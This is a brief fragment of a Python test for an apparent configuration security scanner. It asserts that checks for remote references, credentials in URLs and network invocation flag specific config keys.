    assert result.success
    failed = {check.details["key_path"]: check for check in result.checks if check.status == CheckStatus.FAILED}
    assert failed["model_url"].name == "Remote Configuration Reference"
    assert failed["settings.callback_url"].name == "Remote Configuration Reference"
    assert failed["documentation.url"].name == "Config URL Credential Check"
    assert failed["documentation.url"].severity == IssueSeverity.WARNING
    assert failed["postprocess"].name == "Config Network Invocation"
